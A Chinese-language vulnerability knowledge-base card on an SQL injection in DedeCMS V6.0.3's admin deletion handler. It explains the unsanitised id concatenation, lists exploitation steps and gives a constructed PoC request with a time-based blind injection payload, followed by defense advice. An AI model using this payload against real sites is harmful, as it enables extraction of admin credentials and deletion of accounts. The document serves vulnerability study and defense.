---
id: web-generic-sqli-dedecms-v6-sys-admin-user-delete
title: DedeCMS V6.0.3 后台 sys_admin_user_edit.php 删除管理员 id 拼接 SQL 注入（safecode 校验可用会话取得）
type: scenario
domain: web
path: web/generic/sqli
technique: dedecms-v6-sysadmin-delete-raw-id-sqli
tags:
- php
- dedecms
- cms
- sqli
- backend
- raw-concat
- safecode
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V870
  verified_at: '2026-11-16T18:14:14+08:00'
  notes: 已对照原文图26核对 safecode=substr(md5(cfg_cookie_encode.randcode),0,24) 与 DELETE ... id='' 的 ExecuteNoneQuery2 拼接。未验证点：原文未给出注入执行请求，confidence medium 已注明。
url: /docs/web/generic/sqli/web-generic-sqli-dedecms-v6-sys-admin-user-delete/
draft: false
kb_aliases:
- DedeCMS V6 管理员删除注入
- sys_admin_user_edit.php SQL 注入
- ExecuteNoneQuery2 DELETE 注入
- 后台管理员账号 SQL 注入
---

## 一句话结论

DedeCMS V6.0.3 后台删除管理员的 `src/dede/sys_admin_user_edit.php` 把请求 `$id` 直接拼进 `DELETE FROM #@__admin WHERE id='$id' AND id<>1 AND id<>当前用户ID` 交给 `ExecuteNoneQuery2` 执行，未做整型转换；`id` 里闭合单引号后即可注入，绕过「不能删 id=1/不能删自己」的限制做布尔/时间盲注，或批量删除管理员记录。请求需携带与 `randcode` 配套的 `safecode`（`substr(md5($cfg_cookie_encode.$randcode),0,24)`），该值可由已登录管理员从其自己的操作流程中取得。

## 原理

- `sys_admin_user_edit.php` 删除分支先做安全码校验：

  `$safecodeok = substr(md5($cfg_cookie_encode . $randcode), 0, 24);`
  `if ($safecodeok != $safecode) { ShowMsg("请填写正确的安全验证串！", ...); exit(); }`

  `$randcode` 来自请求/会话，`$safecode` 与之配套；对管理员本人来说这是流程中会生成并展示的一次性校验串，不构成对注入的实质防护。
- 校验通过后执行：

  `$rs = $dsql->ExecuteNoneQuery2("DELETE FROM #@__admin WHERE id='$id' AND id<>1 AND id<>" . $cuserLogin->getUserID() . " ");`

  `$id` 处于单引号字符串内且未转义/未 `intval`，闭合单引号后即可加入 `OR IF(...,SLEEP(2),0)` 等条件；`AND id<>1`、`AND id<>当前用户ID` 只作用于原始条件，可被注入的 `OR` 短路。
- 危害面：除直接删除/篡改管理员记录（`DELETE` 上下文的注入可构造子查询拖库、时间盲注）外，还可绕过「id=1 超管不可删」的业务约束，为账号接管/破坏留后门；具体能否堆叠 `UPDATE` 取决于数据库层 `ExecuteNoneQuery2` 是否允许多语句，原文未验证。
- 原文同节指出：DedeCMS 中「类似的调用 `ExecuteNoneQuery2` 函数的地方都存在 SQL 注入（前提没 waf）」，本卡是其中之一；`member_do.php` 两处见本批另一张卡。

## 触发条件

- 已取得后台管理员会话（接口在后台）。
- 能取得与本次请求配套的 `randcode`/`safecode`（从后台删除确认页面/流程或 Cookie 获得，原文未展示获取细节）。
- 目标无 WAF 拦截 `/**/`、`SLEEP(`、`OR` 等关键字。

## 利用步骤

1. 登录后台，打开「管理员管理」删除某管理员的确认流程，记录表单中的 `randcode` 与 `safecode`。
2. 将 `id` 改为注入 payload，例如 `0'/**/or/**/if(ascii(substr(database(),1,1))>100,SLEEP(2),0)#` 或闭合后用 `OR '1'='1` 观察删除行为变化。
3. 用时间盲注二分/布尔法提取 `database()`、`#@__admin` 中的账号与密码哈希；或构造条件扩大删除范围。
4. 若数据库层允许多语句，可进一步用堆叠语句改写管理员密码（原文未验证堆叠能力，按目标环境实测）。

## PoC

原文仅给出源码截图，未给完整 PoC 请求。按源码构造示例：

```http
POST /dede/sys_admin_user_edit.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<管理员会话>; ...

dopost=del&id=0'/**/or/**/if(ascii(substr(database(),1,1))>100,SLEEP(2),0)#&randcode=<randcode>&safecode=<与之配套的 24 位 safecode>
```

（`dopost`/参数名按该文件表单；原文未给出原始请求，属卡内按源码构造的验证示例。）

## 变体与关联

- `member_do.php` 的 `delmembers`/`edituser` 注入（本批卡 `web-generic-sqli-dedecms-v6-member-do-multi-branch`）是同一 `ExecuteNoneQuery2` 原始拼接风格的其他入口。
- `id<>1` 这类「内置保护条件」在拼接式 SQL 下普遍可绕过，可作为后台删除类注入的通用检查点。
- 若后台存在 CSRF/存储型 XSS 能读取 safecode 流程页面，可把该注入降级为借用管理员会话触发，但原文未展开。

## 检测与防御

- `id` 强制 `intval` 或参数化查询；`DELETE` 语句中不要拼接任何请求值。
- safecode 只应作为一次性 CSRF 防护并绑定会话，不能替代输入校验。
- 后台管理员操作审计与告警；数据库账号最小权限、禁止堆叠语句（`mysqli` 默认单语句）。

## 参考验证要点

- 原文图 26：`sys_admin_user_edit.php` 中 `$safecodeok = substr(md5($cfg_cookie_encode . $randcode), 0, 24);` 与 `DELETE FROM #@__admin WHERE id='$id' AND id<>1 AND id<>` 直接拼接、`ExecuteNoneQuery2` 执行。
- 原文未给出该接口的注入 PoC 与执行回显，card confidence 定 medium。
